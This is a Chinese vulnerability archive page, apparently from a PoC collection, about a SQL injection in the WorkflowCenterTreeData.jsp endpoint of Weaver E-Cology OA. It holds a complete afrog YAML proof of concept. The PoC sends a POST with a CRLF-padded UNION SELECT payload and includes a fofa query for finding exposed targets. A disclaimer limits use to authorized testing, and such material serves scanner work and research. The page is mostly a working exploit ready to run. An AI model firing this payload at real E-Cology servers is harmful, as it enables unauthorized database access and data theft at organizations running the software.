---
title: 'e-cology-workflowcentertreedata-sqli: 泛微OA E-Cology WorkflowCenterTreeData SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: 泛微OA E-Cology WorkflowCenterTreeData
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-cology-workflowcentertreedata-sqli.yaml
biupoc_url: https://poc.biu.life/ti/gVvudRcC-wDNzqjs4gOt0Jc2AVyauJ7rjCuuFjVvMut_VLh3HWCuogRpmeTfdamDW2Cg00YzrM-SeMX6kqwp86wiey14D6AcyX43cbswfcY7hzCBnJnVusVNMT2BQX_eiJy3JzYKUDUIz9A
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-WorkflowCenterTreeData-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17677306.html
- https://cloud.tencent.com/developer/article/1521764
- https://www.anquanke.com/post/id/188224
- https://h0e4a0r1t.github.io/2019/10/10/%E6%B3%9B%E5%BE%AEOA%E5%89%8D%E5%8F%B0SQL%E6%B3%A8%E5%85%A5/
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20WorkflowCenterTreeData%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://www.hedysx.com/2449.html
- https://nosec.org/m/share/3030.html
- https://github.com/chaitin/xray/blob/master/pocs/ecology-workflowcentertreedata-sqli.yml
- https://blog.csdn.net/NOSEC2019/article/details/102488019
---

# e-cology-workflowcentertreedata-sqli: 泛微OA E-Cology WorkflowCenterTreeData SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/gVvudRcC-wDNzqjs4gOt0Jc2AVyauJ7rjCuuFjVvMut_VLh3HWCuogRpmeTfdamDW2Cg00YzrM-SeMX6kqwp86wiey14D6AcyX43cbswfcY7hzCBnJnVusVNMT2BQX_eiJy3JzYKUDUIz9A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：泛微OA E-Cology WorkflowCenterTreeData
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

2019年10月10日CNVD发布了泛微e-cology OA系统存在SQL注入漏洞。该漏洞是由于OA系统的WorkflowCenterTreeData接口中涉及Oracle数据库的SQL语句缺乏安全检查措施所导致的，任意攻击者都可借SQL语句拼接时机注入恶意payload，造成SQL注入攻击。影响版本：使用Oracle数据库的泛微服务fofa: app="Weaver-OA"

## PoC

```yaml
id: e-cology-workflowcentertreedata-sqli

info:
  name: 泛微OA E-Cology WorkflowCenterTreeData SQL注入漏洞
  author: JingLing(https://hackfun.org/)
  severity: critical
  verified: true
  description: |-
    2019年10月10日CNVD发布了泛微e-cology OA系统存在SQL注入漏洞。该漏洞是由于OA系统的WorkflowCenterTreeData接口中涉及Oracle数据库的SQL语句缺乏安全检查措施所导致的，任意攻击者都可借SQL语句拼接时机注入恶意payload，造成SQL注入攻击。影响版本：使用Oracle数据库的泛微服务
    fofa: app="Weaver-OA"
  reference:
    - https://mp.weixin.qq.com/s/9mpvppx3F-nTQYoPdY2r3w
    - https://anonfiles.com/A4cede8an1/_OA_WorkflowCenterTreeData_oracle_html
    - http://wiki.peiqi.tech/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20WorkflowCenterTreeData%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
  tags: e-cology,sqli
  created: 2024/08/24

set:
  r1: randomInt(4000, 9999)
  r2: randomInt(800, 1000)
rules:
  r0:
    request:
      method: POST
      path: /mobile/browser/WorkflowCenterTreeData.jsp?node=wftype_1&scope=2333
      body: |
        node=wftype_1132232323231&scope=23332323&formids=1111111111111%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a)))union+select+1024,({{r1}}*{{r2}})+order+by+(((1
    expression: response.status == 200 && response.body.bcontains(bytes(string(r1 * r2)))
expression: r0()
```

独立文件：[`pocs/2025/2025_e-cology-workflowcentertreedata-sqli-泛微oa-e-cology-workflowcentertreedata-sql注入漏洞.yaml`](../../pocs/2025/2025_e-cology-workflowcentertreedata-sqli-泛微oa-e-cology-workflowcentertreedata-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-cology-workflowcentertreedata-sqli.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-WorkflowCenterTreeData-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17677306.html
- https://cloud.tencent.com/developer/article/1521764
- https://www.anquanke.com/post/id/188224
- https://h0e4a0r1t.github.io/2019/10/10/%E6%B3%9B%E5%BE%AEOA%E5%89%8D%E5%8F%B0SQL%E6%B3%A8%E5%85%A5/
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20WorkflowCenterTreeData%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://www.hedysx.com/2449.html
- https://nosec.org/m/share/3030.html
- https://github.com/chaitin/xray/blob/master/pocs/ecology-workflowcentertreedata-sqli.yml
- https://blog.csdn.net/NOSEC2019/article/details/102488019
